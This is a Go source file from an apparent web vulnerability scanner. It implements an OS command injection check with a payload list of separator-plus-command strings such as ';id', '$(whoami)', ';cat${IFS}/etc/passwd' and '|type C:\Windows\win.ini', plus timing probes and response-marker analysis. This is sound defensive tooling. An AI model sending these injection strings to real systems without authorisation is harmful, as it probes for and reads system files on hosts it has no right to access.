package activescan

import (
	"regexp"
	"strconv"
	"strings"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/scanner"
)

// cmdOutMarkers are strong command-output signatures. They are matched as
// literal substrings of file/command output, never of the request itself,
// and must be absent from the baseline response.
var cmdOutMarkers = []string{
	"root:x:0:0:",
	"[extensions]",
	"Volume in drive",
	"Directory of ",
	"Microsoft Windows [Version",
	`nt authority\system`,
}

var cmdSleepRE = regexp.MustCompile(`(?i)sleep\s+(\d+)`)
var whoamiLineRE = regexp.MustCompile(`^[a-z_][a-z0-9_-]{1,30}$`)

// cmdInjectionCheck is the Phase-5 vertical slice: output-based detection
// across separator/command variations, a conservative whoami line
// differential (tentative only), and time-based fallback at Deep.
var cmdInjectionCheck = Check{
	ID:        "cmd_injection",
	Title:     "OS command injection",
	VulnClass: "command-injection",
	Severity:  scanner.High,
	Contexts: []intruder.PayloadContext{
		intruder.CtxQuery, intruder.CtxForm, intruder.CtxJSON, intruder.CtxPath, intruder.CtxRaw,
	},
	Groups: []ProbeGroup{
		{Level: 1, Role: "cmdout", Append: true, Payloads: []string{
			";id", "|id", "&&id", "$(id)", "`id`",
		}},
		{Level: 2, Role: "cmdout", Append: true, Payloads: cmdVariationPayloads()},
		{Level: 3, Role: "cmdtime", Append: true, Payloads: []string{
			"; sleep 5", "| sleep 5", "&& sleep 5",
		}},
	},
	Analyze: analyzeCmdInjection,
}

// cmdVariationPayloads expands separators × commands. Bounded:
// 6 separators × 3 commands = 18, + substitution forms and an IFS variant.
func cmdVariationPayloads() []string {
	seen := map[string]bool{";id": true, "|id": true, "&&id": true, "$(id)": true, "`id`": true}
	var out []string
	add := func(s string) {
		if !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	seps := []string{"; ", "| ", "|| ", "&& ", "& ", "%0a"}
	cmds := []string{"id", "whoami", "cat /etc/passwd"}
	for _, sep := range seps {
		for _, cmd := range cmds {
			add(sep + cmd)
		}
	}
	add("$(whoami)")
	add("$(cat /etc/passwd)")
	add(";cat${IFS}/etc/passwd")
	add("|type C:\\Windows\\win.ini")
	return out
}

func analyzeCmdInjection(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
	if base == nil || base.Flow == nil {
		return nil
	}
	baseBody := bodyOf(base)
	var tentative *Analysis

	for g, grp := range defs {
		if grp.Role != "cmdout" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" || r.Flow == nil {
				continue
			}
			body := bodyOf(r)
			if m := cmdUIDRE.FindString(body); m != "" && !cmdUIDRE.MatchString(baseBody) {
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "Command output marker " + strconv.Quote(m) + " elicited by probe " + strconv.Quote(r.Payload) + " at " + pt.Location + " parameter '" + pt.Name + "' (absent from baseline)."}
			}
			for _, marker := range cmdOutMarkers {
				if !strings.Contains(body, marker) || strings.Contains(baseBody, marker) {
					continue
				}
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "Command output marker " + strconv.Quote(marker) + " elicited by probe " + strconv.Quote(r.Payload) + " at " + pt.Location + " parameter '" + pt.Name + "' (absent from baseline)."}
			}
			// whoami differential: a bare username line that baseline lacks.
			// Pages have many single-token lines, so this never exceeds
			// tentative confidence.
			if strings.Contains(r.Payload, "whoami") && tentative == nil {
				if line := diffTokenLine(baseBody, body); line != "" {
					tentative = &Analysis{Found: true, Confidence: "tentative", Evidence: flatIndex(groups, g, i),
						Detail: "Possible command injection at " + pt.Location + " parameter '" + pt.Name + "': whoami probe introduced username-like line " + strconv.Quote(line) + " absent from baseline (unconfirmed by strong output markers)."}
				}
			}
		}
	}

	// Time-based fallback (Deep): delay tracks the requested sleep.
	for g, grp := range defs {
		if grp.Role != "cmdtime" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" {
				continue
			}
			m := cmdSleepRE.FindStringSubmatch(r.Payload)
			if m == nil {
				continue
			}
			secs, err := strconv.Atoi(m[1])
			if err != nil || secs <= 0 {
				continue
			}
			if timingMatches(base, r, secs) {
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "Time-based command injection at " + pt.Location + " parameter '" + pt.Name + "': probe " + strconv.Quote(r.Payload) + " delayed the response to " + r.Duration.String() + "."}
			}
		}
	}
	if tentative != nil {
		return tentative
	}
	return nil
}

// diffTokenLine returns the first line present in body but not base that is
// a bare username-shaped token, or "".
func diffTokenLine(baseBody, body string) string {
	baseLines := map[string]bool{}
	for _, l := range strings.Split(baseBody, "\n") {
		baseLines[strings.TrimSpace(l)] = true
	}
	for _, l := range strings.Split(body, "\n") {
		t := strings.TrimSpace(l)
		if t != "" && !baseLines[t] && whoamiLineRE.MatchString(t) {
			return t
		}
	}
	return ""
}
